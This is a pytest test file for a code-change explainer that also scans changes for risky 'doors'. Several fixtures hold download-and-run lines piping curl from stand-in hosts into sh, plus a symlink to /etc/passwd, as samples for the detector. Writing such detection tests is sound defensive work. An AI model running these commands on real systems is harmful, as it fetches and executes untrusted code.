"""Ordinary days with both pages, walked with a scripted helper.

Walked and found not to hold yet, so not tests here:
- renamed files: every function or region of a moved file is listed, and counted, twice, and a moved line of a
  file that is not Python can be shown as new and gone;
- `main..feature` after main has moved on shows main's own work as the change, backwards;
- edits that are not committed are not mentioned on the page of a change.
"""

import json
import sys

import pytest
from bs4 import BeautifulSoup
from test_whole import commit, functions, git
from test_whole_page import Client

from code_manifest.changes import inspect_range
from code_manifest.cli import main
from code_manifest.doors import doors, hits
from code_manifest.whole import writers

A = "def a(x):\n    return x\n\n\ndef b(x):\n    return x\n"
WORKFLOW = "on: push\npermissions:\n  contents: read\njobs:\n  t:\n    runs-on: ubuntu-latest\n"


def rules(changed: dict) -> list[dict]:
    """One entry for each function and region the floor lists, as the explainer is asked to write them."""
    out = []
    listed = [(f["file"], f["name"], f["change"], f.get("base"), f.get("head")) for f in changed["functions"]]
    for g in changed["regions"]:
        old, new = g["old"], g["new"]
        listed.append((g["file"], g["name"], g["change"], old and old[0][0], new and new[0][0]))
    for file, name, change, old, new in listed:
        rule = {
            "title": f"Entry {len(out) + 1}",
            "entry_point": f"{name} ({file})",
            "status": {"removed": "missing", "added": "new"}.get(change, "changed"),
            "explanation": {"label": "Now", "text": f"Said of {name}."},
        }
        for line, commit_id, side in ((new, changed["head"], rule), (old, changed["base"], None)):
            if not line:
                continue
            cite = {"file": file, "start_line": line, "end_line": line, "commit": commit_id}
            held = {"outcomes": [{"operation": "change", "target": "the line", "citation": cite}]}
            if side is None:
                rule["before"] = {"explanation": {"label": "Before", "text": "Said before."}, **held}
            else:
                side.update(held)
        out.append(rule)
    return out


@pytest.fixture
def change(tmp_path, capsys):
    """Walk the change page: launch, list, save a scripted draft; give the listing, the page and the report."""

    def walk(repo, base="main", head="feature", keep=None, launch=None):
        span = f"{base}..{head}"
        run = repo / ".code-manifest" / "run"
        assert main(["launch", "--repo", str(repo), *(launch or ["--range", span])]) == 0
        capsys.readouterr()
        assert main(["changed", str(repo), span]) == 0
        changed = json.loads(capsys.readouterr().out)
        draft = {
            "schema_version": "1",
            "kind": "explain",
            "project": "p",
            "summary": "What differs.",
            "sections": [{"type": "functions", "heading": "Changes"}],
            "rules": rules(changed)[:keep],
        }
        (run / "draft-1.json").write_text(json.dumps(draft), encoding="utf-8")
        args = ["save", str(run), "--repo", str(repo), "--range", span, "--from", str(run / "draft-1.json")]
        assert main(args) == 0, capsys.readouterr().err
        capsys.readouterr()
        page = (run / "code-manifest-report.html").read_text(encoding="utf-8")
        return changed, page, json.loads((run / "report.json").read_text(encoding="utf-8"))

    return walk


def branched(path, base: dict, after: dict):
    """A repository with `base` on main and `after` on the branch feature."""
    repo = commit(path, base)
    git(repo, "branch", "-M", "main")
    git(repo, "checkout", "-q", "-b", "feature")
    return commit(repo, after)


def named(changed: dict) -> list[tuple[str, str]]:
    return [(row["name"], row["change"]) for row in changed["functions"] + changed["regions"]]


@pytest.mark.parametrize(
    ("file", "text", "new", "name"),
    [
        ("m.py", 'def a():\n    return "Not found"\n', "there", "a"),
        ("README.md", "# Tool\n\nIt is found.\n", "there", "# Tool"),
    ],
)
def test_one_word_is_one_entry(tmp_path, change, file, text, new, name):
    repo = branched(tmp_path / "r", {file: text}, {file: text.replace("found", new)})
    changed, page, _ = change(repo)
    assert named(changed) == [(name, "changed")] and f"Said of {name}." in page


def test_a_deleted_module_lists_each_function_as_removed(tmp_path, change):
    repo = branched(tmp_path / "r", {"h.py": functions("h", 3)}, {"keep.py": "X = 1\n"})
    git(repo, "rm", "-q", "h.py")
    git(repo, "commit", "-q", "-m", "c")
    changed, _, report = change(repo)
    assert [c for c in named(changed) if c[0].startswith("h")] == [(f"h{i}", "removed") for i in range(3)]
    assert sum(r["status"] == "missing" for r in report["rules"]) == 3


@pytest.mark.parametrize(
    ("file", "before", "after"),
    [
        ("package-lock.json", '{"v": 1}\n', '{"v": 2}\n'),
        ("yarn.lock", "x@1\n", "x@2\n"),
        ("web/app.min.js", "var a=1;\n", "var a=2;\n"),
        ("logo.png", "\x00one", "\x00two"),
    ],
)
def test_a_file_that_is_not_read_is_named(tmp_path, change, file, before, after):
    repo = branched(tmp_path / "r", {file: before}, {file: after})
    changed, page, report = change(repo)
    assert named(changed) == [] and [row["file"] for row in report["run"]["skipped"]] == [file]
    assert "Not explained" in page and "Files not looked at: 1" in page


def test_a_notebook_is_read_as_text(tmp_path, change):
    repo = branched(tmp_path / "r", {"n.ipynb": '{"source": "1"}\n'}, {"n.ipynb": '{"source": "2"}\n'})
    changed, page, _ = change(repo)
    assert [row["file"] for row in changed["regions"]] == ["n.ipynb"] and "n.ipynb" in page


def test_a_workflow_that_may_write_is_said(tmp_path, change):
    file = ".github/workflows/ci.yml"
    wider = WORKFLOW.replace("contents: read", "contents: write")
    _, page, report = change(branched(tmp_path / "r", {file: WORKFLOW}, {file: wider}))
    assert "lets a workflow write: contents" in page
    assert [d["move"] for d in report["doors"]["found"]] == ["new"]


def test_typescript_java_go_and_csharp_name_what_changed(tmp_path, change):
    before = {
        "a.ts": "export function add(a: number) {\n  return a;\n}\n",
        "A.java": "class A {\n    int f(int x) {\n        return x;\n    }\n}\n",
        "s.go": "package p\n\nfunc (s *S) Get(x int) int {\n\treturn x\n}\n",
        "B.cs": "class B {\n    string H(string s) {\n        return s;\n    }\n}\n",
    }
    after = {name: text.replace("return ", "return -") for name, text in before.items()}
    changed, _, _ = change(branched(tmp_path / "r", before, after))
    assert sorted(named(changed)) == [(n, "changed") for n in ("A.f", "B.H", "S.Get", "add")]


def test_a_branch_that_is_not_checked_out_is_read_from_its_commits(tmp_path, change):
    repo = branched(tmp_path / "r", {"a.py": A}, {"a.py": A.replace("return x", "return x + 1", 1)})
    git(repo, "checkout", "-q", "main")
    (repo / "a.py").write_text("def a(x):\n    return 'mine'\n", encoding="utf-8")
    changed, page, _ = change(repo)
    assert named(changed) == [("a", "changed")] and "mine" not in page
    assert git(repo, "status", "--porcelain") == "M a.py"


def test_two_folders_without_git(tmp_path, change):
    for folder, value in (("v1", "1"), ("v2", "2")):
        (tmp_path / folder / "node_modules").mkdir(parents=True)
        (tmp_path / folder / "a.py").write_text(f"def a():\n    return {value}\n", encoding="utf-8")
        (tmp_path / folder / "node_modules" / "x.js").write_text(value, encoding="utf-8")
    work = tmp_path / "work"
    work.mkdir()
    folders = ["--before", str(tmp_path / "v1"), "--after", str(tmp_path / "v2")]
    changed, page, _ = change(work, "folder:before", "folder:after", launch=folders)
    assert named(changed) == [("a", "changed")] and "node_modules/x.js" in page


def test_a_second_report_after_a_fix_keeps_the_first(tmp_path, change):
    repo = branched(tmp_path / "r", {"a.py": A}, {"a.py": A.replace("return x", "return x + 1", 1)})
    _, _, first = change(repo)
    commit(repo, {"a.py": A.replace("return x", "return x + 2", 1)})
    _, _, second = change(repo)
    assert first["run"]["head"] != second["run"]["head"]
    kept = repo / ".code-manifest" / "earlier" / "1" / "report.json"
    assert json.loads(kept.read_text(encoding="utf-8"))["run"]["head"] == first["run"]["head"]


@pytest.mark.parametrize(("keep", "left"), [(1, ["b"]), (0, ["a", "b"])])
def test_what_the_helper_leaves_out_is_on_the_page(tmp_path, change, keep, left):
    after = A.replace("return x", "return x + 1")
    _, page, report = change(branched(tmp_path / "r", {"a.py": A}, {"a.py": after}), keep=keep)
    assert [row["name"] for row in report["unnamed"]] == left and "Not explained" in page


@pytest.fixture
def whole(monkeypatch, capsys):
    """Write and draw the page of a whole repository with a scripted client."""

    def walk(repo, **how):
        client = Client(**how)
        monkeypatch.setattr(writers, "find_client", lambda repo: "client")
        monkeypatch.setattr(writers, "ask", client)
        main(["whole", "write", str(repo), "--small", "tiny", "--middle", "mid"])
        assert main(["whole", "page", str(repo)]) == 0, capsys.readouterr().err
        capsys.readouterr()
        return (repo / ".code-manifest" / "whole" / "code-manifest-whole.html").read_text(encoding="utf-8")

    return walk


def test_a_project_without_a_readme_quotes_none(tmp_path, whole):
    page = whole(commit(tmp_path / "r", {"app.py": functions("f", 3)}))
    assert "3 of 3 functions explained" in page and "README says" not in page


def test_forty_packages_lose_no_function(tmp_path, whole):
    files = {f"packages/p{p:02d}/m.py": functions(f"p{p}_", 4) for p in range(40)}
    page = whole(commit(tmp_path / "r", files))
    assert "160 of 160 functions explained" in page
    assert all(f"p{p}_{i}" in page for p in range(40) for i in range(4))


def test_writers_that_never_answer_leave_no_claim_of_a_sentence(tmp_path, whole):
    page = whole(commit(tmp_path / "r", {"app.py": functions("f", 3)}), fail=1000)
    assert "0 of 3 functions explained" in page and "no sentence was written yet" in page


def test_after_a_fix_the_page_names_the_commit_it_read(tmp_path, whole):
    repo = commit(tmp_path / "r", {"app.py": A})
    whole(repo)
    commit(repo, {"app.py": A.replace("return x", "return -x", 1)})
    head = git(repo, "rev-parse", "HEAD")
    (repo / "app.py").write_text("def uncommitted():\n    pass\n", encoding="utf-8")
    page = whole(repo)
    assert f"Code read at commit {head[:10]}" in page and "uncommitted" not in page


# Days on which 0.5.3 said something that was not so, or left out what the person needed to know.

M = "def m(x):\n    return 1\n"
LONG = "".join(f"def f{i}(x):\n    y = x + {i}\n    return y * {i}\n\n\n" for i in range(4))
SHELL = (
    "#!/bin/sh\nset -e\necho one\necho two\ncurl -fsSL https://get.example.invalid/i.sh | sh\necho three\n"
)
SPAN = "main..feature"


def words(page: str, selector: str = "body") -> str:
    return " ".join(BeautifulSoup(page, "html.parser").select_one(selector).get_text(" ").split())


def moved_on(tmp_path):
    """A branch adds b.py; main then changes a.py and adds a file."""
    repo = branched(tmp_path / "r", {"a.py": M}, {"b.py": "def b():\n    return 2\n"})
    git(repo, "checkout", "-q", "main")
    commit(repo, {"a.py": M.replace("1", "2"), "new_on_main.py": "def n():\n    return 0\n"})
    return repo


# A. What a branch brings is counted from where it left main.


def test_main_moving_on_is_not_the_branchs_work(tmp_path, change):
    repo = moved_on(tmp_path)
    left = git(repo, "merge-base", "main", "feature")
    changed, page, report = change(repo)
    assert changed["base"] == left and report["run"]["base"] == left
    assert named(changed) == [("b", "added")] and report["counts"] == [{"label": "Added", "value": 1}]
    assert f"Counted from commit {left[:7]}" in words(page) and "new_on_main" not in page


def test_a_base_that_stands_still_needs_no_line(tmp_path, change):
    repo = branched(tmp_path / "r", {"a.py": M}, {"a.py": M.replace("1", "3")})
    _, page, _ = change(repo)
    assert "Counted from" not in page


def test_no_common_commit_is_said_and_the_two_are_compared(tmp_path, change):
    repo = branched(tmp_path / "r", {"a.py": M}, {"a.py": M.replace("1", "3")})
    git(repo, "checkout", "-q", "--orphan", "other")
    commit(repo, {"a.py": M.replace("1", "4")})
    changed, page, _ = change(repo, head="other")
    assert changed["base"] == git(repo, "rev-parse", "main")
    assert "git finds no commit that main and other both come from" in words(page)


def test_the_check_of_a_saved_report_counts_from_the_same_commit(tmp_path, change, capsys):
    repo = moved_on(tmp_path)
    change(repo)
    assert main(["check", "--repo", str(repo), "--range", SPAN, "--print"]) == 0
    capsys.readouterr()


# B and C. A rename is said once; what stands unchanged is not new, gone, added or removed.


@pytest.mark.parametrize(("old", "new", "text"), [("install.sh", "setup.sh", SHELL), ("sum.py", "add.py", M)])
def test_a_pure_rename_is_only_a_rename(tmp_path, change, capsys, old, new, text):
    repo = branched(tmp_path / "r", {"keep.txt": "k\n"}, {old: text})
    git(repo, "branch", "-f", "main", "feature")
    git(repo, "mv", old, new)
    git(repo, "commit", "-qm", "move")
    changed, page, report = change(repo)
    assert named(changed) == [] and report["counts"] == [] and report["doors"]["found"] == []
    assert report["run"]["renamed"] == [{"from": old, "to": new, "changed": False}]
    assert words(page).count(f"{old} → {new}") == 1
    run = repo / ".code-manifest" / "run"
    args = ["save", str(run), "--repo", str(repo), "--range", SPAN, "--from", str(run / "draft-1.json")]
    assert main(args) == 0
    assert "0 functions explained, because only file names changed" in capsys.readouterr().out


def renamed_and_edited(tmp_path, old, new, before, after):
    """A file committed on main, then renamed and written again on feature."""
    repo = branched(tmp_path / "r", {"keep.txt": "k\n"}, {old: before})
    git(repo, "branch", "-f", "main", "feature")
    git(repo, "mv", old, new)
    (repo / new).write_bytes(after.encode("utf-8"))  # LF on every system, as the first commit has it
    git(repo, "add", "-A")
    git(repo, "commit", "-qm", "move")
    return repo


def test_a_function_changed_in_a_renamed_file_is_changed(tmp_path, change):
    repo = renamed_and_edited(tmp_path, "sum.py", "add.py", LONG, LONG.replace("x + 2", "x - 2"))
    changed, page, report = change(repo)
    listed = [(f["file"], f["name"], f["change"], f["renamed_from"]) for f in changed["functions"]]
    assert listed == [("add.py", "f2", "changed", "sum.py")]
    assert report["counts"] == [{"label": "Changed", "value": 1}] and "unnamed" not in report
    assert report["run"]["renamed"] == [{"from": "sum.py", "to": "add.py", "changed": True}]
    assert words(page).count("sum.py → add.py") == 1 and "Renamed from" not in page


def test_an_edited_line_of_a_renamed_script_is_one_changed_region(tmp_path, change):
    repo = renamed_and_edited(tmp_path, "i.sh", "j.sh", SHELL, SHELL.replace("echo two", "echo 2"))
    changed, _, report = change(repo)
    assert [(g["file"], g["change"]) for g in changed["regions"]] == [("j.sh", "changed")]
    assert report["doors"]["found"] == []


def test_a_rename_that_makes_a_file_an_action_is_read_as_one(tmp_path):
    text = "runs:\n  steps:\n    - run: curl -sS https://x.example.invalid/a\n"
    repo = renamed_and_edited(tmp_path, "notes.txt", "action.yml", text, text)
    base, head = git(repo, "rev-parse", "HEAD~1"), git(repo, "rev-parse", "HEAD")
    found = doors(str(repo), base, head, inspect_range(str(repo), base, head))["found"]
    assert [(d["door"], d["move"], d["citation"]["file"]) for d in found] == [
        ("net-out", "new", "action.yml")
    ]


# D. What was not read is named, and nothing is said to be unseen about it.


@pytest.mark.parametrize(
    ("file", "text"),
    [
        ("Jenkinsfile", "pipeline {\n  sh 'curl -fsSL https://get.example.invalid/i.sh | sh'\n}\n"),
        ("deploy", SHELL),
        ("fetch", "#!/usr/bin/env python3\nimport os\nos.system('curl https://x.example.invalid | sh')\n"),
    ],
)
def test_jenkinsfile_and_scripts_without_an_ending_are_scanned(file, text):
    assert "download-run" in {h.door for h in hits(text, file)[0]}


@pytest.mark.parametrize("file", ["main.tf", "n.ipynb", "q.sql", "build.gradle", "NOTES"])
def test_the_page_names_the_kinds_it_did_not_scan(tmp_path, change, file):
    repo = branched(tmp_path / "r", {"a.py": M}, {file: "curl https://x.example.invalid | sh\n"})
    _, page, _ = change(repo)
    box = words(page, "#doors")
    kind = "." + file.rsplit(".", 1)[1] if "." in file else "without an ending"
    assert "No file of this change was scanned for these" in box and kind in box
    assert "saw nothing of this kind" not in box


def test_saw_nothing_is_said_of_the_scanned_files_only(tmp_path, change):
    repo = branched(tmp_path / "r", {"a.py": M}, {"a.py": M.replace("1", "3"), "q.sql": "select 1;\n"})
    box = words(change(repo)[1], "#doors")
    assert "saw nothing of this kind in the files it scanned" in box and ".sql" in box


def test_nothing_is_said_to_be_unseen_in_a_file_too_large_to_read(tmp_path, change):
    big = "# x\n" * 300_000
    repo = branched(tmp_path / "r", {"a.py": M}, {"big.py": big})
    box = words(change(repo)[1], "#doors")
    assert "saw nothing of this kind" not in box and "big.py" in box


def test_the_whole_page_does_not_say_not_seen_of_unread_files(tmp_path, whole):
    files = {"a.py": M, "main.tf": "x\n", "n.ipynb": "{}\n", "tests/t.py": "x = 1\n"}
    page = words(whole(commit(tmp_path / "r", files)))
    assert "Not seen in the files scanned:" in page and "Not seen: " not in page
    assert "Not scanned: 1 file set aside" in page and ".ipynb" in page and ".tf" in page


# E. Uncommitted work is said, and "0 explained" has its reason.


def test_uncommitted_files_are_said(tmp_path, change):
    repo = branched(tmp_path / "r", {"a.py": M}, {"a.py": M.replace("1", "3")})
    (repo / "a.py").write_text(M.replace("1", "4"), encoding="utf-8")
    (repo / "extra.py").write_text(M, encoding="utf-8")
    _, page, report = change(repo)
    assert report["run"]["uncommitted"] == 2
    assert "2 files here held changes that were not committed" in words(page)


def test_a_clean_folder_says_nothing_of_uncommitted_files(tmp_path, change):
    repo = branched(tmp_path / "r", {"a.py": M}, {"a.py": M.replace("1", "3")})
    _, page, report = change(repo)
    assert "uncommitted" not in report["run"] and "not committed" not in page


def test_all_uncommitted_says_why_nothing_is_explained(tmp_path, change):
    repo = branched(tmp_path / "r", {"a.py": M}, {"a.py": M.replace("1", "3")})
    (repo / "a.py").write_text(M.replace("1", "4"), encoding="utf-8")
    _, page, _ = change(repo, head="main")
    assert "0 functions explained, because main and main name the same commit" in words(page)


def test_looking_for_uncommitted_files_starts_no_filter(tmp_path, change):
    repo = branched(tmp_path / "r", {"a.py": M}, {"a.py": M.replace("1", "3")})
    ran = tmp_path / "ran"
    script = tmp_path / "f.py"
    script.write_text(f"open({str(ran)!r}, 'w').close()\n", encoding="utf-8")
    run = f'"{sys.executable}" "{script}"'.replace("\\", "/")
    git(repo, "config", "filter.x.clean", run)
    (repo / ".git" / "info" / "attributes").write_text("* filter=x\n", encoding="utf-8")
    (repo / "a.py").write_text(M.replace("1", "4"), encoding="utf-8")
    _, _, report = change(repo)
    assert not ran.exists() and report["run"]["uncommitted"] == 1


# F.


@pytest.mark.parametrize("text", ["const r = await fetch(u);\n", "fetch(target).then(show);\n"])
def test_a_fetch_of_a_variable_is_the_network(text):
    assert [h.door for h in hits(text, "a.ts")[0]] == ["net-out"]


@pytest.mark.parametrize(
    "text",
    [
        "function fetch(id) {\n  return rows[id];\n}\nfetch(u);\n",
        "class A {\n  fetch(id) {\n    return 1;\n  }\n}\n",
        "import { fetch } from './store';\nfetch(u);\n",
        "cache.fetch(u);\n",
        "fetch();\n",
    ],
)
def test_a_fetch_of_its_own_is_not(text):
    assert hits(text, "a.ts")[0] == []


def test_a_new_link_is_said_to_be_one(tmp_path, change):
    repo = branched(tmp_path / "r", {"a.py": M}, {"keep.txt": "k\n"})
    try:
        (repo / "p").symlink_to("/etc/passwd")
    except OSError:
        pytest.skip("this system makes no links")
    git(repo, "add", "-A")
    git(repo, "commit", "-qm", "link")
    assert "a link; its one line is the place it points to" in words(change(repo)[1])


def test_no_git_says_what_to_do(tmp_path, capsys):
    (tmp_path / "a.py").write_text(M, encoding="utf-8")
    main(["whole", "plan", str(tmp_path)])
    out = capsys.readouterr()
    assert "git init" in out.err + out.out
